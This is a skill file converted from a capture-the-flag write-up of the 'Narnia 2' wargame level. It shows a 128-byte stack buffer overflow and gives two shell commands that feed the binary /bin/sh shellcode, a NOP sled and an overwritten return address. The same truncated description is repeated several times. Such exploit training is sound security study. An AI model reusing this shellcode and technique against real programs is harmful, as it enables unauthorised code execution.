---
id: challenge-narnia-2-ede1db
name: Narnia 2
description: The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address to whatever by replacing XXXX in our dev string with something else. Breakpointing after the strcpy s
category: pwn
triggers: [narnia 2, buffer_overflow, unknown, narnia]
tools: [python, gdb]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: chrispritchard-ctf-writeups-bb86fd6b6b2b
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Narnia 2

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-bb86fd6b6b2b.json` (`TECH-ABC2424227AE081D`)
**Source validation:** `imported`

## When to use

- Narnia 2
- buffer_overflow
- Unknown

## Steps

### 1. Steps

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address t

```bash
./narnia2 $(echo -e "\xeb\x0e\x31\xdb\x5b\x31\xc9\x31\xd2\x31\xc0\x83\xc0\x0b\xcd\x80\xe8\xed\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xa8\xd5\xff\xff")
```

**Expected:** return address that attempts to force the program to jump back into the buffer when it returns from main.

### 2. Steps (command 2)

The buffer size is 128. I am going to insert the shellcode from narnia1 I came up with, prefixed with NOP instructions and post fixed with a return address that attempts to force the program to jump back into the buffer when it returns from main. Running GDB with the following string: ABCDEFGHIJKLMNOPQRSTUVWXYZ67890123456789AAAABBBBCCCCDDDDEEEEFFFFGGGGHHHHIIIIJJJJKKKKLLLLMMMMNNNNOOOOPPPPQQQQRRRRSSSSTTTTUUUUVVVVWWWWXXXXYYYYZZZZ Causes ret to be overflown with XXXX. So we can set the ret address t

```bash
./narnia2 $(echo -e "\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\x90\xeb\x0e\x31\xdb\x5b\x31\xc9\x31\xd2\x31\xc0\x83\xc0\x0b\xcd\x80\xe8\xed\xff\xff\xff\x2f\x62\x69\x6e\x2f\x73\x68\xc0\xd5\xff\xff")
```

**Expected:** return address that attempts to force the program to jump back into the buffer when it returns from main.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
